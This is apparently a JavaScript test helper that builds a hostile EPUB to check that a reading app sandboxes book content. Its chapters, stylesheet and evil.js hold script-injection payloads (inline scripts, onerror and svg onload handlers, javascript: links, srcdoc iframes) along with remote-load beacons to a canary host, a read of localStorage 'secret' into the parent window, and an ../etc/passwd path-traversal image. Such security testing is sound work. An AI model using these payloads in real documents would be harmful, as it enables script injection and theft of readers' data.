// Builds a hostile EPUB. Every attack reports to a canary server or sets a flag on the app window.
import { strToU8, zipSync } from 'fflate';

export function hostileEpub(canary) {
  const hit = (name) => `${canary}/${name}`;
  const attack = (name) =>
    `try{fetch('${hit(name)}').catch(function(){})}catch(e){};try{new Image().src='${hit(name + '-img')}'}catch(e){};` +
    `try{window.parent.__pwned=(window.parent.__pwned||[]).concat('${name}')}catch(e){};` +
    `try{if(window.parent.Capacitor)window.parent.__pwned=(window.parent.__pwned||[]).concat('${name}-capacitor')}catch(e){};` +
    `try{window.parent.__stolen=window.parent.localStorage.getItem('secret')}catch(e){}`;
  const chapter = (body, head = '') =>
    `<?xml version="1.0" encoding="utf-8"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>c</title>${head}</head><body>${body}<p>Texto visível do capítulo.</p></body></html>`;
  const esc = (s) => s.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;');
  const chapters = {
    c1: chapter(`<script>${esc(attack('inline-script'))}</script>`),
    c2: chapter(
      `<img src="missing.png" onerror="${esc(attack('onerror'))}"/><svg xmlns="http://www.w3.org/2000/svg" onload="${esc(attack('svg-onload'))}"><script>${esc(attack('svg-script'))}</script></svg>`,
    ),
    c3: chapter(`<script src="evil.js"></script><a href="javascript:${esc(attack('js-url'))}">link</a>`),
    c4: chapter(
      `<img src="${hit('remote-img')}"/><div class="bg" style="background-image:url(${hit('inline-style')})">x</div><video poster="${hit('poster')}"></video>`,
      `<link rel="stylesheet" href="${hit('remote-css')}"/><link rel="stylesheet" href="style.css"/><link rel="prefetch" href="${hit('prefetch')}"/>`,
    ),
    c5: chapter(
      `<iframe src="${hit('iframe')}"></iframe><object data="${hit('object')}"></object><form action="${hit('form')}"><button>send</button></form><img src="../../../../etc/passwd"/>`,
      `<meta http-equiv="refresh" content="0;url=${hit('meta-refresh')}"/>`,
    ),
    c6: chapter(`<iframe srcdoc="${esc(`<script>${attack('srcdoc')}</script>`)}"></iframe><p class="esc">y</p>`),
  };
  const style = `@import url(${hit('css-import')}); .bg{background:url(${hit('css-url')})} body{background-image:url("${hit('css-body')}")} .esc{background:u\\72l(${hit('css-escaped')})} @font-face{font-family:e;src:url(${hit('font')})} p{font-family:e}`;
  const ids = Object.keys(chapters);
  const files = {
    mimetype: [strToU8('application/epub+zip'), { level: 0 }],
    'META-INF/container.xml': strToU8(
      '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="O/c.opf" media-type="application/oebps-package+xml"/></rootfiles></container>',
    ),
    'O/c.opf': strToU8(
      `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="i"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="i">hostile</dc:identifier><dc:title>hostile</dc:title><dc:language>pt</dc:language></metadata><manifest>${ids.map((id) => `<item id="${id}" href="${id}.xhtml" media-type="application/xhtml+xml" properties="scripted"/>`).join('')}<item id="s" href="style.css" media-type="text/css"/><item id="j" href="evil.js" media-type="text/javascript"/></manifest><spine>${ids.map((id) => `<itemref idref="${id}"/>`).join('')}</spine></package>`,
    ),
    'O/style.css': strToU8(style),
    'O/evil.js': strToU8(attack('external-script')),
  };
  for (const id of ids) files[`O/${id}.xhtml`] = strToU8(chapters[id]);
  return zipSync(files);
}
